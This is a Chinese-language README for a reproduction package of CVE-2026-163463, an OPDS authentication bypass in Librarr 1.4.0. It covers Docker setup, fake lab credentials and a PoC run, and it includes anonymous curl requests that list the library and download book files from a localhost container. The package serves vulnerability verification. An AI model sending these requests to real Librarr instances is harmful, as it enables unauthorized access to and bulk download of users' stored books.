# Librarr 1.4.0 —— CVE-2026-163463 复现交付

Librarr 1.4.0 `isExempt()` 对 `/opds` 前缀无差别豁免，导致已启用鉴权的实例上匿名客户端
可列举书库、触达搜索路由并按自增 ID 下载全部已存书籍（CWE-306，未认证访问）。

## 交付内容

- `MANIFEST.json` —— 交付契约（镜像 digest、tar sha256/bytes、瘦身审计、CVE 条目）。
- `REPORT-CVE-2026-163463.md` —— 复现报告（复现结果：PASS）。
- `poc/cve-2026-163463.py` —— 单文件 PoC，`python3` 直接运行。
- `evidence/CVE-2026-163463.pcap` + `SHA256SUMS` + `MAP.tsv` —— 抓包证据。
- 镜像 tar **不在本目录**，放在外部 tar 目录（`*.tar`；校验和以 `MANIFEST.json` 的
  `tar_sha256` / `tar_bytes` 为准，不要依赖 `.tar.sha256` 伴生文件）。

## 导入与启动

```bash
docker load -i <外部目录的 *.tar>
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep 'librarr:1.4.0' | head -1)

# 起容器（-P 每次重新分配宿主端口，用 docker port 现查）
docker run -d -P --name librarr_repro "$IMG"
HP=$(docker port librarr_repro 5050/tcp | head -1 | sed 's/.*://')
```

`-P` 会把端口发布到宿主机**所有接口**，仅在隔离环境使用，用完 `docker rm -f librarr_repro`。

## 复现该漏洞需要的环境（启用鉴权 + 有书）

默认（不配任何环境变量）的容器是**开放实例**（`/api/library` 也返回 200），
证明不了鉴权绕过。要复现 CVE-2026-163463，需要按下面配置启动：

```bash
mkdir -p run/data/incoming run/books/ebooks
printf '{"version":1}\n' > run/data/sources.json   # 本地空索引源 registry（离线，避免外联）

docker run -d -P --name librarr_repro \
  -e AUTH_USERNAME=libadmin -e AUTH_PASSWORD=Librarr-Repro-Pass-2026 \
  -e LIBRARR_PORT=5050 -e LIBRARR_DB_PATH=/data/librarr.db \
  -e LIBRARR_SOURCES_PATH=/data/sources.json -e EBOOK_DIR=/books/ebooks \
  -e WISHLIST_CLEANUP_ENABLED=false \
  -v "$PWD/run/data":/data -v "$PWD/run/books":/books "$IMG"
HP=$(docker port librarr_repro 5050/tcp | head -1 | sed 's/.*://')
```

然后在书库里放一本 EPUB（**这一步带凭据，属于环境准备；PoC 本身完全匿名**）：

```bash
# 1) 把任意 EPUB 放到容器内 /data/incoming/sample-book.epub（宿主机即 run/data/incoming/）
# 2) 管理员登录拿会话 Cookie
curl -s --noproxy '*' -c ck.txt -H 'Content-Type: application/json' \
  -d '{"username":"libadmin","password":"Librarr-Repro-Pass-2026"}' \
  http://127.0.0.1:$HP/api/login
# 3) 导入到书库（得到 library_items.id=1，文件被整理进 /books/ebooks）
curl -s --noproxy '*' -b ck.txt -H 'Content-Type: application/json' \
  -d '{"files":[{"path":"/data/incoming/sample-book.epub","title":"Sample Book","author":"Repro Author","media_type":"ebook","copy":true}]}' \
  http://127.0.0.1:$HP/api/import/files
```

## 一键验证

```bash
# 对照 + 触发一次做完；期望末行 REPRO_VERDICT: PASS ...
python3 poc/cve-2026-163463.py --target "http://127.0.0.1:$HP"

# 手工冒烟（都无凭据）
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:$HP/api/library    # 期望 401
curl -s --noproxy '*' http://127.0.0.1:$HP/opds/books                                       # 期望 200 + feed 列出书籍
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:$HP/opds/download/1 # 期望 200 + epub
```

## 凭据（假凭据，仅本地实验）

- 单用户遗留鉴权：`AUTH_USERNAME=libadmin` / `AUTH_PASSWORD=Librarr-Repro-Pass-2026`
  （可用环境变量覆盖；未设置 `API_KEY`）。
- 只用于搭建书库；PoC 不使用任何凭据。

## 瘦身审计

- `slimming.profile = repro-rebuild`；`before_bytes = 23855679`（上游镜像
  `ghcr.io/jeremiahm37/librarr:v1.4.0`，alpine 3.21 + ca-certificates/tzdata），
  `after_bytes = 15233973`（scratch 承载层：静态 Go 二进制 + CA 证书包 + `/tmp` + `/data` +
  `/etc/passwd`）；`methods` 见 `MANIFEST.json`。

## 已知现象

- 容器启动后需要 1～2 秒才监听 5050；用轮询而不是固定 sleep。
- 未设置 `LIBRARR_SOURCES_PATH` 时，启动日志会出现拉取默认索引源清单失败的 WARN/ERROR
  （离线环境正常），搜索返回空结果——不影响本漏洞复现。
- 本镜像基于上游 v1.4.0 原版二进制（未改一行代码），只换了对复现无关的基础镜像层。
- 本机抓包（dumpcap）偶发 0 帧，PoC 首尾各留了固定等待让抓包器挂载/落盘；不影响判定逻辑。

## 这个环境不展示什么（边界）

- 只验证了 **v1.4.0 受影响版本**；未在 v1.4.1 修复版上做动态对照（报告 §7）。
- 只验证了单用户遗留鉴权模式；多用户/TOTP/API Key/OIDC 组合未逐一实测。
- `/opds/search` 在离线空索引源下只证明匿名可达并返回 200 feed，未验证触发真实外部源搜索。
- 下载只实测了 `id=1`（书库唯一记录）；顺序枚举行为由源码按主键查找证实。

## 安全声明

- 默认口令是弱口令，仅用于本地隔离实验。**严禁暴露公网或不可信网络**；
  `-P` 会发布到宿主机所有接口，实验结束后 `docker rm -f`。
- 本环境用于漏洞验证，不用于生产。

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-163463 | PASS | 70 | evidence/CVE-2026-163463.pcap | poc/cve-2026-163463.py | REPORT-CVE-2026-163463.md | 未认证访问 OPDS：GET /opds/books 200 列出书库条目 id=1，GET /opds/search 200，GET /opds/download/1 200 返回 epub 且含标记 LIBRARR_REPRO_SAMPLE_PAYLOAD_163463；同实例 /api/library 与 /api/settings 无凭据均 401 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
